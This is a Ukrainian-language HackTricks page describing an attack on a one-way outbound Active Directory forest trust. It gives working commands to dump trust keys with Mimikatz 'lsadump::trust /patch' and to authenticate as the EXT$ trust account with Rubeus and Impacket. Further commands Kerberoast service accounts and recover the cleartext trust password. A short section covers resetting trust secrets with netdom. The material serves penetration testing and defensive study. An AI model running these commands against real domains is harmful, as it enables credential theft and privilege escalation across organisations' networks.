# <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Зовнішній домен лісу — одностороння (вихідна) довіра

{{#include ../../banners/hacktricks-training.md}}

У цьому сценарії **ваш домен** **довіряє** деякі **привілеї** суб’єктам з **іншого домену/лісу**.

## <span class="translation-source-anchor" id="enumeration"></span>Розвідка

### <span class="translation-source-anchor" id="outbound-trust"></span>Вихідна довіра

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

Якщо у вас доступний модуль AD, також перевірте безпосередньо **об’єкт довіреного домену (TDO)** . Це надасть вам необроблені дані довіри з LDAP, які згодом знадобляться, щоб визначити, що буде простішим шляхом: **зловживання FSP/групами** чи **зловживання обліковим записом довіри**:

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

Також перелічіть ресурси, до яких насправді надано доступ іноземним суб’єктам із `CN=ForeignSecurityPrincipals`. Найчастіше корисними виявляються:

- **Локальні права адміністратора** на сервері/контролері домену у вашому поточному домені
- Членство в **спеціальній доменній групі** , яка має ACL для користувачів/комп’ютерів/об’єктів групової політики
- Права на зміну **об’єктів комп’ютерів**, які згодом можуть стати [RBCD](resource-based-constrained-delegation.md), якщо це дозволяє конфігурація довіри

## <span class="translation-source-anchor" id="trust-account-attack"></span>Атака на обліковий запис довіри

Коли створюється одностороння довіра від домену/лісу **B** до домену/лісу **A** (**B довіряє A**), у **A** створюється **обліковий запис довіри** для **B** . З погляду вихідної довіри **A** це корисно, оскільки, якщо згодом ви скомпрометуєте **B** (сторону, що довіряє), то зможете отримати секрет довіри й автентифікуватися назад у **A** як `B$`.<sup>[[1]](#references)</sup>

Важливо розуміти, що пароль і дані Kerberos для цього облікового запису довіри можна отримати з контролера домену в домені, що **довіряє** , за допомогою:<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

Це працює, тому що обліковий запис довіри, створений у **довіреному** домені, є активним суб’єктом, який отримує базові права звичайного доменного користувача в цьому домені. Цього часто достатньо, щоб почати перелічувати об’єкти LDAP, запитувати квитки та знайти наступний шлях підвищення привілеїв.<sup>[[1]](#references)</sup>

Якщо `ext.local` — домен, що **довіряє** , а `root.local` — **довірений** домен, у `root.local` створюється обліковий запис користувача з іменем `EXT$`. Отримання ключів довіри з `ext.local` відкриває облікові дані, які можна використовувати як `root.local\EXT$` для автентифікації в `root.local`:<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

Після цього використайте отриманий ключ **RC4** , щоб автентифікуватися як `root.local\EXT$` у `root.local`:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

Потім перелічіть об’єкти довіреного домену від імені цього суб’єкта, наприклад, виконавши Kerberoasting для цінного SPN у `root.local`:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>У Linux

Якщо ви отримали ключ облікового запису довіри **RC4** , той самий підхід працює в Linux з Impacket:

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

Якщо **RC4** не приймається, використайте відновлений **пароль у відкритому вигляді** (або похідні ключі **AES** ) і застосуйте звичні методи [Over-Pass-the-Hash / Pass-the-Key](over-pass-the-hash-pass-the-key.md) та [Kerberoast](kerberoast.md) з цього початкового доступу.

### <span class="translation-source-anchor" id="key-material-gotchas"></span>Підводні камені ключового матеріалу

Не плутайте **ключі довіри** з **обліковими даними облікового запису довіри**:<sup>[[1]](#references)</sup>

- У односторонніх довірчих відносинах обидві сторони зберігають **TDO**, але фактичний обліковий запис користувача **`EXT$` існує лише в довіреному домені**.
- Поточний пароль облікового запису довіри зберігається в секреті довіри TDO (`NewPassword` / поточний ключ довіри).
- Ключ довіри **RC4** — це найпростіший артефакт для повторного використання з `asktgt` як обліковим записом довіри; у стандартних конфігураціях зазвичай спрацьовує саме цей тип шифрування, оскільки для облікового запису довіри часто не задано `msDS-SupportedEncryptionTypes`.
- Якщо ви розглядаєте **ключі довіри AES**, пам’ятайте: їх не можна взаємозамінювати з ключами AES облікового запису довіри, оскільки солі відрізняються.

Отже, для техніки на цій сторінці краще використовувати або отримані дампом дані **RC4** , або відновлений **відкритий текст** пароля.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>Отримання відкритого пароля довіри

У попередньому сценарії використовувався хеш довіри, а не **відкритий пароль** (який також **дампить mimikatz**).<sup>[[1]](#references)</sup>

Відкритий пароль можна отримати, перетворивши шістнадцяткове значення з виводу \[ CLEAR ] mimikatz і видаливши нульові байти `\x00`:<sup>[[1]](#references)</sup>

![Атака на обліковий запис довіри — отримання відкритого пароля довіри: відкритий пароль можна отримати, перетворивши шістнадцяткове значення з виводу ( CLEAR ) mimikatz і видаливши нульові...](<../../images/image (938).png>)

Іноді під час створення довірчих відносин користувач має вручну ввести пароль для довіри. У цій демонстрації ключем є початковий пароль довіри, тому його можна прочитати. Коли ключ змінюється (за замовчуванням — кожні 30 днів), відкритий текст зазвичай стає нечитабельним для людини, але технічно залишається придатним до використання.<sup>[[1]](#references)</sup>

Відкритий пароль можна використовувати для звичайної автентифікації як обліковий запис довіри замість запиту TGT за допомогою секретного ключа Kerberos цього облікового запису. У цьому прикладі запитуємо в `root.local` з `ext.local` членів групи `Domain Admins`:<sup>[[1]](#references)</sup>

![Атака на обліковий запис довіри — отримання відкритого пароля довіри: відкритий пароль можна використовувати для звичайної автентифікації як обліковий запис довіри замість запиту TGT...](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="practical-limitations"></span>Практичні обмеження

> [!WARNING]
> Облікові записи довіри — незручні суб’єкти безпеки. Інтерактивний вхід, як-от **RUNAS / консоль / RDP** , тут не є типовим способом, а спроби автентифікації через **NTLM** можуть завершитися помилкою `STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT`. Натомість використовуйте **мережевий вхід через Kerberos** (`asktgt`, LDAP, CIFS, Kerberoast).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="persistence--cleanup-note"></span>Примітка щодо збереження доступу й очищення слідів

Якщо захисники зрозуміють, що довірчий домен було скомпрометовано, їм слід змінити секрет довіри **з обох боків** за допомогою `netdom trust ... /resetOneSide ...`. Для оператора це важливо, оскільки **ручне скидання негайно робить старі дані довіри недійсними**, тоді як під час звичайної ротації пароля довіри поточне й попереднє значення зберігаються протягом періоду переходу.<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Фільтр SID як межа безпеки між доменами? (Частина 7) — атака на обліковий запис довіри: від довірчого до довіреного домену](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [Відновлення лісу AD — скидання пароля довіри](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
